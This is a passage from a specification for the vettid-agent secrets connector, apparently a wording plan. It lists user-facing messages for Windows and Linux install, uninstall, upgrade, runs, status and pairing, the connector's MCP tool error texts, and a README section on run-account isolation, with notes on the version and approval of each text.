- **Uninstall, Windows** (`vettid-agent uninstall`, A5.5 part 6, 0.1.35, as vettid/vettid-agent#113 built), NEW, approved by the owner (GC #27968); the texts marked 0.1.54 were listed for the owner in the merge ask of vettid/vettid-agent#209 with vettid/vettid.org#866 and merged on that go. Confirm: "The connector for pairing <n> will be uninstalled: its keys and state are deleted, and the pairing can't be used again." then "Uninstall it? [y/N] " (with its trailing space); on no: "Nothing was removed." Done: "Uninstalled the connector for pairing <n>. The vault still lists the agent: remove it in the VettID app." Before the outcome, the service's answer: "The service answered: <answer>", and/or (0.1.54) "The service did not confirm that it deleted the pairing's keys (<why>)." Stopped after the service's forget: "<The service deleted the pairing's keys and state | The service held no pairing's keys>; nothing else was removed yet.[ The service's start is disabled.] The vault still lists the agent: remove it in the VettID app. Once the reason is dealt with, run uninstall again to remove the rest." (0.1.54) Stopped with `--keys-overwrite` after a forget the service did not confirm, or with no service: "The service did not confirm that it deleted the pairing's keys (<why>), and this uninstall has not overwritten them. Nothing else was removed.[ The service's start is disabled.] Once the reason is dealt with, run uninstall again with --keys-overwrite. The vault is not told: remove the agent in the VettID app as well." Stopped because the keys were not confirmed deleted: "It is not confirmed that the pairing's keys were deleted. Nothing else was removed.[ The service's start is disabled.] Once the reason is dealt with, run uninstall again; or run it with --keys-overwrite to overwrite the pairing's keys as an administrator and go on. The vault is not told: remove the agent in the VettID app as well." Stopped for another reason: "This uninstall removed nothing.[ The service's start is disabled.] Once the reason is dealt with, run uninstall again. The vault is not told: remove the agent in the VettID app as well." After an overwrite: "The pairing's keys and state were overwritten by this uninstall, not deleted by the service." Progress lines: "Ended <n> processes of the run accounts." and "Removed <what>." (The usage text and the `vettid-agent uninstall:` error lines on stderr are left aside, as the install's are.) Something left: "An administrator removes what is listed as left; running uninstall again tries again." then "The vault still lists the agent: remove it in the VettID app."; a file in use: "<file> is removed when the computer restarts (it is in use)." and "Installing pairing <n> again waits until then."; a held profile adds "running uninstall again after the computer restarts tries again".
- **Upgrade, Windows** (`vettid-agent install --upgrade`, A5.5 part 7, 0.1.36, as vettid/vettid-agent#114 built), NEW, as built (listed in the merge ask, GC #28042, merged on the owner's go #28089). Stopped, the program as it was: "Pairing <n> was not upgraded: its program is as it was. Once the reason is dealt with, run the upgrade again." Failed part way: "Pairing <n>'s upgrade failed part way: the connector's start is disabled and its runs are held. An administrator puts the files named back, or runs the upgrade again." The new program does not start: "Pairing <n> was not upgraded: the new program does not start as its connector, so the old one was put back and the connector is as it was." Answer to the hand-over lost: "Pairing <n> is upgraded, but the service's answer to the hand-over was lost, so whether it holds the run accounts' new passwords is not known. Its runs stay held: run the upgrade again." Runs held: "Pairing <n> is upgraded, but its runs stay held. Once the reason is dealt with, run the upgrade again." Other upgrade texts, as built: done, "Upgraded pairing <n>. The run accounts have new passwords, and their scheduled-task entries were checked again."; a file placed, "Replaced <file>."; an old file in use, "<file>, the old version, is removed when the computer restarts (it is in use)."; not elevated, "vettid-agent install: upgrading needs an administrator: run it from a prompt opened with "Run as administrator"."; the service not stopped after the hand-over, "The service could not be stopped after the hand-over (<why>); it stops itself when idle, and what was stored takes effect when it next starts."; the install lock not released, "The install lock could not be released (<why>)." (shown only on the upgraded outcomes: Done, Unknown and Runs held; on Stopped, Half and NoStart it is never printed, 7b x); a program the command can't find: "vettid-agent install: finding this program: <err>" (on stderr). Each failure's outcome text (not the done text) is preceded on stderr by `vettid-agent install: <the error>`, which names the step and the reason (left aside, as the install's are). The service's and `status`'s text for the upgrade's hold: "runs are held: an upgrade of this pairing is under way or stopped part way; runs stay held until an administrator runs vettid-agent install --upgrade --name <n> and it finishes"; when the hold's presence can't be read: "runs are held: whether an upgrade of this pairing is under way could not be read: <why>". The task hold's text now ends "runs stay held until an administrator runs vettid-agent install --upgrade --name <n>, which restores the entries, or removes this pairing and installs it again" (it replaces the 0.1.34 ending "removes this pairing and installs it again"; the 0.1.34 text under Scheduled tasks, Windows, is replaced in place). The service's answers to `tasks_restored`: "A hold on runs is ended only with a new pair of runner passwords." (no pair); after a stored pair, "The runner passwords are stored. They take effect when the service next starts.", then "Runs stay held: <why>" (exit status 5) if its check failed, or, only if a hold kept in its store was cleared, "The hold on runs is ended from the service's next start."
- **Run accounts no record vouches for, Windows** (0.1.56, the owner's b on GC #36358; as vettid/vettid-agent#214 builds it; A5.5), NEW, for the owner's approval in that PR's merge ask. Uninstall, named last, in this order: when the record can't be trusted, "The record of the run accounts' SIDs <file> <why>, so it vouches for no account. Rights and scheduled-task deny entries of run accounts already deleted may be left on their SIDs, which name no account." (`<why>` is "can't be inspected (<error>)", "can't be read (<error>)" or "can't be read: its folder could not be read (<error>)"). For each account under a run account's name that no record vouches for: "The account <name> (<SID>) was not touched: no record of this install says the connector made it. If it is a run account of this pairing, delete it: net user <name> /delete. If it isn't, give it another name.", or, when the record can't be trusted, "The account <name> (<SID>) was not touched: the record of this install's run accounts can't be trusted, so it can't be told from someone else's. If it is a run account of this pairing, delete it: net user <name> /delete. If it isn't, give it another name." For a recorded run account that has another name now: "The run account the connector made as <name> (<SID>) is now named <now>, and was not touched: it keeps its rights (to sign in as a batch job, and the denials of local, network and Remote Desktop sign-in), its scheduled-task deny entries and its entries on shared folders. If it is no longer in use, delete it: net user "<account>" /delete." (`<account>` is `<now>` without its computer's name; the command is shown only for a name of ASCII letters and digits, spaces, dots, hyphens and underscores, and otherwise the last sentence is "If it is no longer in use, delete it in Computer Management, under Local Users and Groups (its name holds characters a command line could take for more than a name, so no command is shown)."). For a run account renamed while uninstall ran: "The run account the connector made as <name> (<SID>) was renamed <now> while uninstall ran, and was then left as it is: its processes were ended, and its entries on shared folders may have been taken off; its rights (to sign in as a batch job, and the denials of local, network and Remote Desktop sign-in) and its scheduled-task deny entries stay. If it is no longer in use, delete it: net user "<account>" /delete." (with the same rule for the command). At a stop, for an account left by its name whose name has another SID, or none, now: "The account <name> (<SID>) was not touched, and while uninstall ran the name came to have the SID <then>, so which account has it is not known and no command is shown: an administrator checks the accounts in Computer Management, under Local Users and Groups.", or with "no account had the name any more" in place of "the name came to have the SID <then>". Shown as soon as they are known: "This pairing's run accounts were given access to these shared folders: <folder>; <folder>." When an account is left, or shared folders may keep entries uninstall can't attribute (each path whole, escaped): "Entries for an account named above, or for a run account whose SID is not known, may be left on these shared folders: <folder>; <folder>. An administrator takes them off by hand, in each folder's Properties, Security." After them, when an account has a run account's name: "Pairing <n> can't be installed again while an account has one of its run accounts' names." The last line, exit status 3: "Uninstalled the connector for pairing <n>, except for what is named above. The vault still lists the agent: remove it in the VettID app." Listed as left (exit status 1): "the run account <name> (<SID>), gone by its name: its SID could not be looked up (<error>), so what may be left of it (its processes, rights and scheduled-task deny entries) was not touched, and the record of the run accounts' SIDs is kept; once the SID can be looked up, run uninstall again"; "the rights and scheduled-task deny entries of the run account <name> (<SID>), already gone: its SID could not be looked up again, so nothing was taken off it, and the record of the run accounts' SIDs is kept; once the SID can be looked up, run uninstall again (<error>)"; "the run account <name> (<SID>), with its rights and scheduled-task deny entries (<error>)"; (0.1.57, NEW, approved, GC #36621) "the rights and scheduled-task deny entries of the run account <name> (<SID>): when it was to be deleted, another account had its name, and then the name was free again or the run accounts could not be looked up again, so neither was taken off, and the record of the run accounts' SIDs is kept; run uninstall again (<error>)"; "the run account <name> (<SID>), with its rights and scheduled-task deny entries: whether it is deleted could not be looked up, so the record of the run accounts' SIDs is kept, and uninstall run again finds out (<error>)"; "the rights of the run account <name> (<SID>), which is deleted; the record of the run accounts' SIDs is kept, so that uninstall run again removes them (<error>)"; "the scheduled-task deny entries for the run account <name> (<SID>), which is deleted; the record of the run accounts' SIDs is kept, so that uninstall run again removes them (<error>)"; and, for one already gone, "the scheduled-task deny entries for the run account <name> (<SID>), already gone (<error>)", "the rights of the run account <name> (<SID>), already gone (<error>)" and "what is left of the run account <name> (<SID>), already gone (<error>)". Listed as removed: "what was left of the run account <name> (<SID>), already gone: any scheduled-task deny entries and rights of its SID". A note when an account has that name now and the name is still on the list (0.1.57): "The name <name> stays on the sign-in screen's list of hidden accounts: an account has that name now, and was left as it is."; when the list can't be read (0.1.57, NEW, approved, GC #36621): "The name <name> may still be on the sign-in screen's list of hidden accounts, which could not be read (<error>): an account has that name now, and was left as it is." In a shared folder's text: "The account <name> (<SID>) has the name of slot <k>'s run account, and no record of this install vouches for it, so it was left as it is and entries for it may give it access: an administrator takes them off by hand, in the folder's Properties, Security." and "Slot <k>'s run account (<SID>) is now named <now> and was left as it is, so its entries still give it access: an administrator takes them off by hand, in the folder's Properties, Security." The stop when the run accounts change while it runs now ends: ". Nothing more was removed. Run uninstall again: it leaves as it is any account that the record of this install doesn't vouch for, and names it". `uninstall --help` adds: "An account with a run account's name that the install's record does not vouch for, and a run account renamed since, are left as they are and named last. Exit status: 0, all removed; 3, removed except for what is named last; 1, something else was left, or nothing was removed." Install, refused: "An account named <name> (<SID>) is on this computer. That is the name of one of this pairing's run accounts, and the connector doesn't take an account over. If it is a run account that an earlier install or uninstall of this pairing left, delete it: net user <name> /delete. If it isn't, give it another name. Then run this again." Install's undo: "it was made, but the record of the run accounts' SIDs <file> could not be written: <error>"; "the run account <name> is removed, but the record of the run accounts' SIDs <file> could not be written again without it: <error>"; "the run account <name> is removed, but its scheduled-task deny entries could not all be taken off (<error>); the record of the run accounts' SIDs <file> keeps its SID, so that uninstall takes them off"; "the run account <name> is removed, but its rights could not all be taken off (<error>); the record of the run accounts' SIDs <file> keeps its SID, so that uninstall takes them off"; "the run account <name> is removed, but its scheduled-task deny entries (<error>) and its rights (<error>) could not all be taken off; the record of the run accounts' SIDs <file> keeps its SID, so that uninstall takes them off"; "the run account <name>: whether it is deleted could not be looked up (<error>); the record of the run accounts' SIDs <file> keeps its SID, so that uninstall finds out"; "the run account <name> (<SID>) is now named <now>, so it was left as it is, with its rights and scheduled-task deny entries; the record of the run accounts' SIDs <file> keeps its SID, so that uninstall names it"; and for an account made whose rights could not be taken off after its delete, "the rights of the run account <name>, made and deleted again (<error>)". For an account the record never named, each of these that says what the record keeps (0.1.57) ends instead "; no record of this install names its SID (the record of the run accounts' SIDs <file> could not be written), so an administrator deals with it by hand". A failed deny add's error ends " (the entries already made stay, for the undo)" when it had made one (0.1.57). Upgrade and repair, refused, the whole line ("repaired" for a repair): "vettid-agent install: the connector was not upgraded: the record of this install's run accounts, <file>, <what>, so they can't be told from someone else's. Nothing was changed. Run uninstall, then install and pair again" (`<what>` is "is missing", "can't be read (<error>)" or "lists only one of them"), and "vettid-agent install: the connector was not upgraded: the run account <name> is not there. Nothing was changed. Run uninstall, then install and pair again"; then "Pairing <n> was not upgraded: its program is as it was." or "Pairing <n> was not repaired: no password or file was changed, and its runs are as they were." with no offer to run it again. A record still held open by another program after the retries: "vettid-agent install: the connector was not upgraded: the record of this install's run accounts, <file>, is in use by another program, so it can't be read now (<error>). Nothing was changed", then the usual line, which says to run it again. ("Pair again" holds: uninstall deletes the pairing's keys.) Removed: the upgrade's "Recorded the run accounts' SIDs, which this install had not."
- **Output folder refused, Windows** (A3.8b, the copy-back's destination, 0.1.31), NEW, owed: one fixed text for a destination reached through a link (`ErrLinkInPath`) and one for a request's output path that is not the folder's final path (`ErrNotFinalPath`); the second must not say that no link was used.
- **Administrator member** (`member_is_admin`, the stub, any tool, on Windows; on Linux the text below; 0.1.17, GC #15862 a), NEW: "Your account is an administrator on this computer, so the connector in its own account does not work for it: it cannot protect its keys from an administrator's programs. Use a standard account for the agent, or use the connector in your own account, as the README says (it can use secrets, but not run programs or open proxies)."
- **Configuration refused** (`config_refused`, the stub, 0.1.17; **not built, withdrawn in 0.1.57:** the stub answers "No service" instead, see "Refused by account"; the text stays here for the record), NEW: "The connector's settings are not as they should be, so this program did not use them. Tell your administrator to run `vettid-agent install --upgrade`."
- **Some output files not copied back, binding changed** (the run's answer, 0.1.17), NEW: "Files were not copied back: the folder is no longer allowed for this item."
- **Some output files not copied back** (the run's answer, with the result, 0.1.17), NEW, shown only when it applies: "Some files were not copied back: <names> (too many or too large, not a plain file, or not named in the request)." And, for a file that held the secret: "These files had the secret replaced before they were copied back: <names>."
- **Runs and proxies off** (`status` of the same-account connector, 0.1.16), NEW: "Runs and proxies are off: the connector runs in this agent's account."
- **No service** (`service_not_running`; the stub, any tool when the channel is missing, 0.1.16), NEW. Windows: "The connector service is not running. Start it from Services, or ask your administrator to run `vettid-agent install --upgrade`." Linux and macOS (a member cannot start a system service): "The connector service is not running. Tell your administrator."
- **Refused by account** (`not_allowed`, 0.1.57; as the code shows them since the stub was built, and vettid/vettid-agent#212), NEW, for the owner's approval in this change's merge ask. (1) The channel can't be opened by this account: its access list refuses the account, or, on Windows, the pairing's configuration file is there and this account may not open it, whether or not the service runs. Every tool of the stub, and `status`, `pair`, `forget` and `share` with `--name` once they come to ask the service: "This account can't open this pairing's connector service: only the member it belongs to can, and an administrator running as administrator." (2) The channel opens and the service answers `not_allowed`: the account isn't the member, or the service can't tell who it is, or, on Linux, whether the member is an administrator (no answer yet, or none while the service's accounts are refused); so the member too can see it. Every tool of the stub, and `status`: "Only the member this pairing belongs to can use its tools; an administrator can only pair it, forget it or ask its status." (`pair`, `forget` and `share` refused so show the "This needs an administrator" text above; a member who is an administrator has a text of its own.) On Windows, a configuration file that is missing, that is identified as a folder or a link, that can't be opened for another reason, or that opens and then fails its check (its owner or access list, its size, its content) is "No service"; on Linux the stub reads none.
- **`share`, the service's answer can't be read** (Windows, 0.1.57, A5.5a; vettid/vettid-agent#215; before the list of what to write, or a refusal, has come whole and in its proper form), NEW, approved by the owner (GC #36467): "vettid-agent share: the connector service's answer can't be read (<error>). No access list was written, but the share may already be recorded as unfinished, which keeps runs from starting in the folder: `vettid-agent status` shows it. Run share again." For `share --remove`: "vettid-agent share: the connector service's answer can't be read (<error>). No entry was removed, but the folder may already be recorded as being removed, which keeps runs from starting in it: `vettid-agent status` shows it. Run share --remove again."
- **Versions differ** (`versions_differ`; the stub, 0.1.16), NEW: "The connector service and this program are different versions. Ask your administrator to run `vettid-agent install --upgrade`." (A5.5 and A5.6 define `--upgrade`; A5.4 does not yet, owed.)
- **Secondary logon not started** (a run, Windows, 0.1.19, GC #15936), NEW: "The secondary logon service could not be started (it is disabled, or not allowed for the connector), so programs cannot be run. Ask your administrator to set the Secondary Logon service to Manual in Services and to check that the connector's service account may start it." `vettid-agent install` shows the same text as a warning when it finds the service Disabled or not startable by that account. (0.1.19, fix round) The text names the service account: "... check that the connector's service account (`vettid-agent-<n>`, the pairing's) may start it." (0.1.26: withdrawn; runs no longer use the secondary logon service, A3.10c, GC #22326 a; the text stays here for the record and is not shown.)
- **The run account could not sign in** (a run, Windows, 0.1.19, GC #15936), NEW: "The account the program runs in could not sign in: <reason>. Tell your administrator." The reason is named by the Windows error number: 1385, "it is not allowed to sign in at this computer's screen (the local sign-in right is missing)"; 1330, "its password has expired"; 1909, "it is locked out"; 1326, "its password is wrong"; 1907, "its password must be changed"; 1058, "the Secondary Logon service is disabled" (with the text above); any other, "Windows error <number>". Measured: 1385, 1907 and 1058; the others are documented, not measured. (0.1.26, A3.10c: runs sign in with a batch logon, so 1385 now means the batch logon right is missing. **The 1385 reason is now exactly (owner-approved, a on GC #22441):** "the runner account isn't allowed to sign in as a batch job (the batch sign-in right is missing). Reinstall the connector to grant it." The 0.1.19 reason for 1385 above is replaced and no longer shown. 1058 no longer occurs on this path (runs do not use the Secondary Logon service), and its 0.1.19 reason is no longer shown: a 1058 is given the "Windows error <number>" form. The numbers are re-measured for `LogonUser` in vettid/vettid-agent#77.) `status`, NEW, for a locked runner: "One of the connector's run accounts is locked out, so programs cannot run in it until an administrator unlocks it."
- **The program could not be started safely** (a run, Windows, 0.1.19, second review round, the lead's call), NEW: "The program could not be started safely (<step>)." `<step>` names the failed step (the desktop, the station entry, the working folder (0.1.27: the folder's own open and check, the lead's call; 0.1.46: for a run in `work/`, also a final path outside it; for one in a member folder the open has its own text, "Folder not openable"), the report pipe, the output pipes, the job with its assignment and UI limits, the lock, an access list, the restricted token, the start, the launcher's report, the ids, the image, the job, the resume); `status` and the Event Log name it too. (0.1.26) The new steps of A3.10c use these names, with no new name and no new member text: the token's logon SID (or not exactly one), the token's default list, a run folder's grant, `key/`'s creation, the `key/` entry removal, the program token's own list (set or read back) and the secret's grant are "an access list"; the launcher's token lock, an exit code other than 0 after a success report, and a launcher not confirmed gone before the program's resume (A3.10c) are "the lock"; a failed `CreateProcessAsUser`, the service's of the launcher or the launcher's of the program, each carrying its lists, is "the start", and so are the secret's writing, the launcher's write of the runner-owned key file and, for an `env` secret or the key file, the secret pipe's creation or client check and the value's write; the launcher's place in its job is "the job with its assignment and UI limits"; the SID mismatch, early or late, is "the launcher's report"; a failed `LogonUser` gets the sign-in text above. (0.1.27) The duplicate of the held working folder's handle or the held entry's into the program, and a listable working folder that could not be listed, are "the start"; the folder duplicate's `AccessCheck`, and an entry's `AccessCheck` that fails (a denial passes the entry over), are "an access list"; the working-folder checks before and after the resume, a non-null slot, a missing `cwd` file id or handle value, a held entry whose ids or parent do not match, and a report giving neither an entry nor a reason (AGENT-SEPARATE-ACCOUNT 0.1.7 §3 (c)) are "the resume"; a working folder with entries none of which can be held shows "Working folder in use" (one or more busy) or "Working folder not openable" (all denied) below, not this text (GC #24215, #24385). Which name is shown: a failed step the launcher reported, first; with no report, "the launcher's report"; a success report followed by an exit code other than 0, "the lock". If removing the station entry or closing the desktop after a run fails, the slot stays out of use (below) and `status` names it.
- **A program stopped just after it started** (a run, Windows, 0.1.27, owner approval GC #24165), NEW: "The program was stopped just after it started: VettID could not confirm it was running in the approved folder. It may have done some work before it was stopped." Shown when the working-folder check after the resume (A3.10c; AGENT-SEPARATE-ACCOUNT 0.1.7 §3 (c) (2)) ends a program that has started, in place of "The program could not be started safely (the resume)."; `status` and the Event Log add that it was started and then ended (or had exited), with its exit code.
- **The working folder became a link** (a run, Windows, 0.1.27, owner approval GC #24165), NEW: "During this run, the working folder was changed into a link to another folder. The program may have read or written files there. Check the folder before you use this run's results." Shown on the run's result, in `status` and in the Event Log when the check at the run's end (§3 (c) (3)) finds the held working folder a reparse point whose tag redirects (a name surrogate: a mount point, a symbolic link and the like); another tag is reported by its tag without this text.
- **Working folder in use** (a run, Windows, 0.1.27, owner decision a, GC #24215; 0.1.28: also when no link tried can be held and one or more was busy, AGENT-SEPARATE-ACCOUNT 0.1.8), NEW: "The program could not start: files in its working folder are held open by another program. Close the other program and try again." Shown when a working folder has entries, the launcher can hold none of them, and one or more is held open by someone else (the rest, if any, not openable by the program or reparse points; GC #24385) (AGENT-SEPARATE-ACCOUNT 0.1.7 §3 (c), "the working folder in use"); the program is not started.
- **Working folder not openable** (a run, Windows, 0.1.27, owner decision a, GC #24385), NEW: "The program could not start: it cannot open any file in its working folder. Check the folder's permissions and try again." Shown when a working folder has entries none of which can be held and none of which is held open by someone else: the program's token may open none of them, an open failed for another reason, or (0.1.28) its entries are all links (reparse points) none of which can be held, or of a class not measured (AGENT-SEPARATE-ACCOUNT 0.1.8 §3 (c), "the working folder not openable"); the program is not started.
- **Channel name taken** (`status`, 0.1.16), NEW: "Another program took the connector's channel name, so the service did not start. Restart the computer; if it happens again, tell your administrator."
- **A run slot out of use** (a run tool's answer when no slot can be used, 0.1.16), NEW: "No program can run now: the connector's run slots were not cleaned up after their last runs and stay out of use. Tell your administrator; `vettid-agent status` says which." When one slot is out of use and the other is busy, a new run is answered with this text, not "Two programs are already running". `status`, NEW, for one slot: "One of the connector's two run slots is out of use because it could not be cleaned up after a run; one program can run at a time."
- **No TPM 2.0, install stops** (`vettid-agent install` on Linux, 0.1.16, GC #15786 c), NEW: "This computer has no TPM 2.0, so the connector's keys cannot be tied to its hardware. To install anyway, run `vettid-agent install --no-tpm`: the keys are then protected by this computer's host key, which an administrator can read."
- **`--no-tpm` notice** (`install` with `--no-tpm`, 0.1.16), NEW: "Installed without a TPM 2.0: the connector's keys are protected by this computer's host key, which an administrator can read and which is not tied to this hardware."
- **Host key** (`status`, 0.1.16), NEW: "Keys: protected by this computer's host key, not a TPM 2.0 (installed with --no-tpm)."
- **`--no-tpm` with a TPM 2.0** (`install`, 0.1.16), NEW: "This computer has a TPM 2.0, so --no-tpm is not allowed. Run `vettid-agent install` without it."
- **Not paired, separate-account mode** (`status`, 0.1.16), NEW: "Not paired. Ask your administrator to run `vettid-agent pair --name <n>`, as the README says." This replaces the `--state-dir` text of the list below, and the "run `vettid-agent pair`" texts, in the mode (`pair` and `forget` are elevated there).
- **`--run-path` or `--run-env` given to a stub** (0.1.16), NEW: "--run-path and --run-env are set in the connector service's configuration by an administrator, not on this command."
- **`--run-path`, changeable, separate-account mode** (when the service reads its configuration, shown in `status` and the system log; 0.1.16), NEW: "--run-path <dir>: this folder, or a folder above it, can be changed by your account or by a user who is not an administrator. Use a folder only an administrator can change." The "(startup)" texts below are for the same-account connector.
- **`--run-env`, bad name** (startup), NEW: "--run-env <name>: this
  variable cannot be passed to programs."
- **`--run-env`, too many** (startup), NEW: "--run-env: at most 32
  names."
- **README**, NEW, in the section on running commands (0.1.16, rewritten
  for the separate-account mode; it applies once the mode is built, and
  until then the README says plainly that runs and proxies are not
  available): "The connector service is installed with
  `vettid-agent install` and runs in its own account. `install`, `pair`,
  `forget`, an upgrade and the uninstaller need an administrator; start
  them only as this README shows. The connector that runs in your own
  account can use items, list the catalog and reveal, but it cannot run
  programs or open proxies; run it as your normal user, never as an
  administrator or root. The first time a program runs with a secret,
  and after every update to it, your phone asks you to approve it and
  shows its fingerprint. Approving pins that exact file. The pin does
  not cover what the program loads or reads, such as its libraries or
  plugins. A run's program runs under a separate account, so the agent
  cannot read its secret, its files or its memory; the program itself
  sees the secret. On Windows the run's account may sign in at this
  computer's screen, and the first process of a run counts as an
  interactive sign-in; the program it starts gets the group "Interactive
  users" as deny-only, which closes Windows' default launch of COM
  servers set to run as "Interactive User" (a path into your own
  session) and anything else granted to that group. It does not close a
  COM server whose launch permission grants Authenticated Users,
  Everyone or Users: such a server can be launched by a run, as the
  Interactive User, which is you, in your own session. Do not give the
  group "Interactive users" access to anything you want kept from runs,
  and do not grant Authenticated Users, Everyone or Users launch
  permission on a COM server set to run as "Interactive User". If the
  account's password leaked, someone could sign in as it at the screen,
  or with `runas`, and would reach what any standard local account on
  this computer reaches, what this pairing shares, and the secrets and
  processes of runs in progress for that account, but not the
  connector's keys; keeping that account's processes alive only keeps
  its run slot out of use. Anyone who guesses the password can lock the
  account, which stops runs until an administrator unlocks it, and
  `vettid-agent status` says so. The account is denied network sign-in,
  so it cannot reach this computer's own shares through `\\localhost` or
  use WMI over the network. The sign-in log is documented to show a
  console sign-in for each run (not measured). Install programs, npm
  tools included, where only an administrator can change them. On
  Windows, for npm tools:
  `npm config set prefix "C:\Program Files\npm-global"`, then, after the
  first install,
  `icacls "C:\Program Files\npm-global" /setowner Administrators /T`,
  since Windows makes you the owner of a folder you create even as an
  administrator. On Linux and macOS, install global npm tools as root
  into a root-owned prefix such as `/usr/local`, never into your home
  folder. An administrator's `npm install -g` runs package scripts as an
  administrator, so install only packages you trust."
  **(0.1.26, not part of the README text: on Windows these parts are
  no longer true, note 0.1.6 §2–§3. "the secrets and processes of
  runs in progress for that account": such a sign-in is a new logon,
  and the per-run logon lock refuses it the secret and the launcher
  and program of every run (on the `LogonUser` path, GC #22326 a,
  measured for an earlier logon, #22418; the launcher confirmed gone
  before the program's resume, #22558), leaving the shares, what a
  run locks with its own explicit list under wbl (Python's private
  folders, explicit-list files and the runner-owned key file while it
  exists, as their owner; the owner's choice #23526; the key file also
  after a service crash until the service starts again), the runner's
  hive while such a logon has it loaded (a run is refused then) and,
  until vettid/vettid-agent#77 round 5b item 22, the program's
  query-limited open; not the run's desktop or station entry, which
  grant the run's logon SID (#77 round 5b item 25). "someone could sign in as it at the
  screen, or with `runas`": console and `runas` sign-in are denied
  (#22440 a); a batch sign-in, or a batch or S4U task as the account,
  remains. "keeping that
  account's processes alive only keeps its run slot out of use": the
  service cannot see those processes, so they do not. "the first
  process of a run counts as an interactive sign-in" and "the program
  it starts gets the group 'Interactive users' as deny-only": a run is
  a batch sign-in, and neither the launcher nor the program has that
  group. "The sign-in log is documented to show a console sign-in for
  each run": a batch (type 4) sign-in. "the run's account may sign in
  at this computer's screen": it is denied console sign-in (#22440 a).
  Owed in the same pass: a counterpart to "Do not give the group
  'Interactive users' access to anything you want kept from runs" for
  the group "Batch", which every token of a run now carries (what
  Batch is granted on a machine is not examined). New wording is owed
  to the owner before release, Ground Control #22106.)**
- **`leash.request_secret` description**, added: "The value becomes
  part of this conversation, and your app may keep it in its history.
  Use leash.execute_action, leash.run_with_secret or leash.open_proxy
  instead when one of them does the job."

Texts in vettid-agent `main` (`0016eea`) and its PR #34 that this plan
did not draft until now, quoted as the code has them, for approval in
one pass (tool errors with their code):

- **Still in flight** (`pending`, `waiting_for_approval` false): "Your
  vault has not answered yet. Check again with leash.check_status."
- **Run pending** (a `leash.run_with_secret` the vault has not
  answered; 0.1.40, as built in vettid/vettid-agent#144, quoted as the
  code has it): "Your vault has not answered this run yet; it may be
  asking your phone. Once it is approved, the run starts on its own,
  even if this session has ended: check its result with
  leash.check_status. If the connector's service stops first, the run
  does not start." **Erratum (0.1.40):** the last sentence becomes "If
  the connector's service stops first, or a pair or forget is made, or
  the connection to your vault ends, the run does not start." Any
  `pair` or `forget` that takes its place, whatever its outcome, or
  the vault connection stopping for good, also gives the waiting run
  back. (The built text still has the
  shorter sentence.)
- **Approval timed out** (`approval_timeout`): "Your phone did not
  answer in time, and the request was dropped. Make it again if you
  still need it."
- **No result kept** (`expired`): "No result is kept for this request:
  a result is returned once and kept at most 10 minutes, and none
  survives a restart of the connector. Make the request again."
- **Session ended first** (`session_required`, a request): "Your access
  session ended before your vault ran this request. Try again."
- **No such field** (`not_found`): "That item has no such field, or the
  field cannot be used this way."
- **Too many held** (`limit`): "Too many requests are waiting for
  approval on your phone. Try again after you answer them."
- **Too many in flight** (`rate_limited_local`, requests): "Too many
  requests are waiting for your vault. Check their status, or try again
  later."
- **Unreadable answer** (`protocol_error`): "Your vault's answer could
  not be read."
- **Connection stopped** (`vault_unreachable`): "The connection to your
  vault has stopped."
- **Bad arguments** (`bad_request`): "The arguments do not match this
  tool's input schema."
- **Bad base64** (`bad_request`, `leash.execute_action`): "The request
  is not valid: data is not standard base64."
- **Local rate limit** (`rate_limited_local`): "Too many tool calls
  from this agent in a short time. Wait a moment and try again."
- **Too many running** (`rate_limited_local`): "Too many tool calls
  from this agent are still running. Wait for their answers and try
  again."
- **Internal** (`internal_error`): "The connector could not complete
  this request."
- **No such grant** (`not_granted`): "Your vault has given this agent
  no such grant. You can change its permissions on your phone."
- **Not presentable** (`not_presentable`): "This grant has no signed
  delegation. Issue it again on your phone."
- **No session for grants** (`session_required`, grants): "This agent
  has no access session with your vault, so its grants cannot be
  confirmed."
- **Grants unconfirmed** (`vault_unreachable`, grants): "This agent's
  grants could not be confirmed with your vault. Try again."
- **Quiet period** (`access_requested` or `access_denied`, appended to
  their texts): "No new request is sent before <15:04> (<reason>)."
  with the reasons "the last request was declined", "the last request
  was not answered", "your vault allows one request every 10 minutes"
  and "at most 6 requests an hour".
- **Unlinked, wipe failed**: "This agent was removed from your vault,
  but its keys could not be deleted from this computer (<error>). Run
  `vettid-agent mcp` again to retry, or delete the state directory (the
  protectors of this version keep no key outside it)."
- **In use**: "state directory is in use by another agent app".

Terminal texts of `vettid-agent pair`, `mcp` and `status` (same
source):

- "Contacting your vault…"
- "Resuming the pairing started earlier on this computer; the wait ends
  at <time>. Approve on your phone only if it shows the code this
  computer showed when the pairing started. If you are not sure a code
  was shown here, reject the pairing on your phone and start again."
- "Standard input is not read: an unfinished pairing is resumed
  instead. To start a new pairing, give the code as an argument or add
  --restart."
- "--passphrase is ignored: the resumed pairing keeps the protection it
  started with."
- "Replacing the earlier state in this state directory failed part of
  the way; it may be gone. Check with `vettid-agent status`."
- "The earlier state in this state directory was kept."
- "Pairing interrupted. To keep waiting, run `vettid-agent pair` again
  (without a code) before <time>; to start over, get a new code from
  your phone."
- "Pairing interrupted before a code to compare was shown; nothing was
  kept. Start again from your phone."
- "An unfinished pairing on this computer was discarded; its keys are
  deleted."
- "The state file that could not be opened was discarded."
- "The existing pairing on this computer was replaced; the old one
  stays listed on your phone until you remove it there."
- "no pairing code was given"; "could not read the pairing code from
  standard input"; "the pairing is not finished: run `vettid-agent
  pair`"; "the state file cannot be opened: <error>".
- `status`: "Not paired. Run `vettid-agent pair --state-dir <dir>`.";
  "Access session: <state> (as last saved; the vault is not
  contacted)", with the states "none", "active (its end is not
  known)", "active until <date>", "ended at <date>" and "not known yet
  (checked with your vault on first use)"; "Paired: not yet; waiting
  for approval on your phone until <time> (run `vettid-agent pair` to
  keep waiting)"; "Paired: no; an unfinished pairing timed out (the
  next `vettid-agent pair` discards it)"; "Paired: no; an unfinished
  pairing (the next `vettid-agent pair` discards it)"; "Keys: protected
  by <the TPM | Windows DPAPI for this user>, bound to this computer";
  "Read without taking the state directory's lock: if `vettid-agent
  mcp` runs for it, this is its last saved state."
- `status`, grants: "Grants: <n>, as your vault sent them on <date>";
  "Grants: none saved yet (listed from your vault when `vettid-agent
  mcp` has access)"; "Grants: the saved grants cannot be read (they are
  listed again from your vault when `vettid-agent mcp` next has
  access)"; "Paused by your vault after repeated refused requests: none
  can be used. You can resume this agent on your phone."; per grant
  "<scope>: asks on your phone" or "allowed automatically", then ", up
  to <n> an hour and <n> a day without asking", ", until <date>",
  ", connections <ids>", " (grant <id>)".

Android (drafts for the ANDROID-PLAN section of §7.4; Android's own
wording rules apply):

